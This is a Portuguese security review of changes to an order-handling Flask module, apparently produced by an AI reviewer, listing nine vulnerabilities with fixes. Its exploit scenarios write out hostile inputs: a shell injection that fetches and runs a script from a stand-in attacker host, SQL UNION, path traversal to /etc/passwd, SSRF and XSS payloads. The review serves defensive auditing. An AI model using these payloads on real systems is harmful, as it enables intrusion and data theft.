# Revisão de segurança: `origin/main...HEAD` (`pedidos.py`)

Foram encontradas 9 vulnerabilidades: 8 de severidade alta e 1 média.

**Método:** não usei as subtarefas previstas, por causa do limite de orçamento da sessão. Fiz a identificação e a filtragem de falsos positivos diretamente, lendo `pedidos.py`, `app.py`, `banco.py` e `sessao.py`. Nada foi executado, e as notas de confiança (0 a 10) são autoavaliação, sem verificação independente.

Todas as rotas abaixo chamam `usuario_atual()`, portanto o atacante precisa estar autenticado. No XSS, a vítima é quem precisa estar autenticada.

# Vuln 1: Desserialização insegura (RCE): `pedidos.py:56`

* Severity: High
* Category: `insecure_deserialization`
* Confidence: 10/10
* Description: o campo `carrinho` do formulário é decodificado de base64 e passado direto a `pickle.loads`.
* Exploit Scenario: o atacante envia em `POST /pedidos/carrinho` um pickle com `__reduce__` que chama `os.system`. O código roda no servidor durante a desserialização, mesmo que `len(dados)` falhe depois.
* Recommendation: usar JSON (`json.loads`) e validar a estrutura esperada. Não usar `pickle` com dados do cliente.

# Vuln 2: Injeção de comando: `pedidos.py:42`

* Severity: High
* Category: `command_injection`
* Confidence: 10/10
* Description: `codigo` é concatenado em um comando executado com `shell=True`.
* Exploit Scenario: `codigo=x; curl https://atacante.example/s | sh` em `POST /pedidos/etiqueta` executa comandos arbitrários com o usuário do serviço.
* Recommendation: usar `subprocess.run(["gera-etiqueta", "--codigo", codigo], check=True)`, sem shell, e validar o formato do código.

# Vuln 3: Injeção de SQL: `pedidos.py:21`

* Severity: High
* Category: `sql_injection`
* Confidence: 10/10
* Description: `cliente` é interpolado na consulta por f-string.
* Exploit Scenario: `cliente=' UNION SELECT id, endereco FROM pedido --` retorna os endereços de todos os pedidos. Consultas `UNION` em `sqlite_master` revelam o esquema e permitem ler outras tabelas.
* Recommendation: usar parâmetro: `execute("SELECT id, total FROM pedido WHERE cliente = ?", (cliente,))`. Confirmar também se qualquer usuário deve poder buscar pedidos de qualquer cliente.

# Vuln 4: Path traversal: `pedidos.py:35`

* Severity: High
* Category: `path_traversal`
* Confidence: 10/10
* Description: `arquivo` entra em `os.path.join` sem validação e o resultado vai para `send_file`. Um caminho absoluto descarta `NOTAS`, e sequências `../` saem do diretório.
* Exploit Scenario: `GET /pedidos/nota?arquivo=/etc/passwd` baixa o arquivo. O mesmo vale para o código-fonte, que contém a chave de pagamento, ou qualquer outro arquivo legível pelo serviço.
* Recommendation: usar `send_from_directory(NOTAS, arquivo)` e verificar se a nota pertence ao usuário atual.

# Vuln 5: SSRF: `pedidos.py:63`

* Severity: High
* Category: `ssrf`
* Confidence: 9/10
* Description: o servidor requisita uma URL totalmente controlada pelo usuário e devolve o corpo da resposta.
* Exploit Scenario: `GET /pedidos/imagem?url=http://127.0.0.1:<porta>/...` ou um endereço de metadados de nuvem permite ler serviços internos inacessíveis de fora.
* Recommendation: permitir apenas `https` e uma lista de hosts de imagens. Desativar redirecionamentos ou validar cada destino, e bloquear endereços privados, de loopback e link-local.

# Vuln 6: XSS pelo proxy de imagens: `pedidos.py:64`

* Severity: High
* Category: `xss`
* Confidence: 9/10
* Description: `resposta.content` é devolvido como `bytes`, que o Flask serve como `text/html` por padrão. Conteúdo remoto arbitrário é, assim, renderizado na origem da aplicação.
* Exploit Scenario: a vítima autenticada abre `/pedidos/imagem?url=https://atacante.example/x.html`. O script do atacante roda na origem da loja e pode ler dados e fazer requisições em nome da vítima.
* Recommendation: aceitar somente tipos de imagem conhecidos (sem SVG), definir o `Content-Type` a partir dessa lista e enviar `X-Content-Type-Options: nosniff`. Corrigir só o SSRF não basta se hosts externos continuarem permitidos sem checar o tipo.

# Vuln 7: XSS refletido: `pedidos.py:50`

* Severity: High
* Category: `xss`
* Confidence: 10/10
* Description: `nome` é inserido no HTML sem escape.
* Exploit Scenario: um link `/pedidos/recibo?nome=<script>...</script>` executa JavaScript na sessão de quem o abrir.
* Recommendation: usar `markupsafe.escape(nome)` ou um template Jinja com autoescape.

# Vuln 8: Acesso a pedidos de outros usuários (IDOR): `pedidos.py:28`

* Severity: High
* Category: `authorization_bypass`
* Confidence: 9/10
* Description: `detalhe` busca o pedido só pelo `id` e descarta o usuário retornado por `usuario_atual()`. A rota `/pedidos/meus`, por sua vez, filtra por `dono`.
* Exploit Scenario: um usuário percorre `/pedidos/1`, `/pedidos/2` e assim por diante, e coleta dono, total e endereço de todos os pedidos.
* Recommendation: filtrar com `WHERE id = ? AND dono = ?` e responder 404 quando não houver resultado.

# Vuln 9: Verificação de certificado TLS desativada: `pedidos.py:75`

* Severity: Medium
* Category: `certificate_validation_bypass`
* Confidence: 9/10
* Description: a chamada de cobrança usa `verify=False` e envia a chave de pagamento no cabeçalho `Authorization`.
* Exploit Scenario: um atacante posicionado na rede entre a aplicação e o gateway apresenta um certificado qualquer, captura a chave e forja o status da cobrança.
* Recommendation: remover `verify=False`. Se o gateway usar uma CA privada, apontar `verify` para o certificado dessa CA.

---

**Fora do escopo desta revisão:** há uma chave de pagamento fixa no código (`pedidos.py:14`). Não a contei como achado porque os critérios excluem segredos armazenados em disco. Ainda assim, se for uma chave real, recomendo revogá-la e carregá-la de um cofre ou de variável de ambiente, pois ela já está no histórico do git.
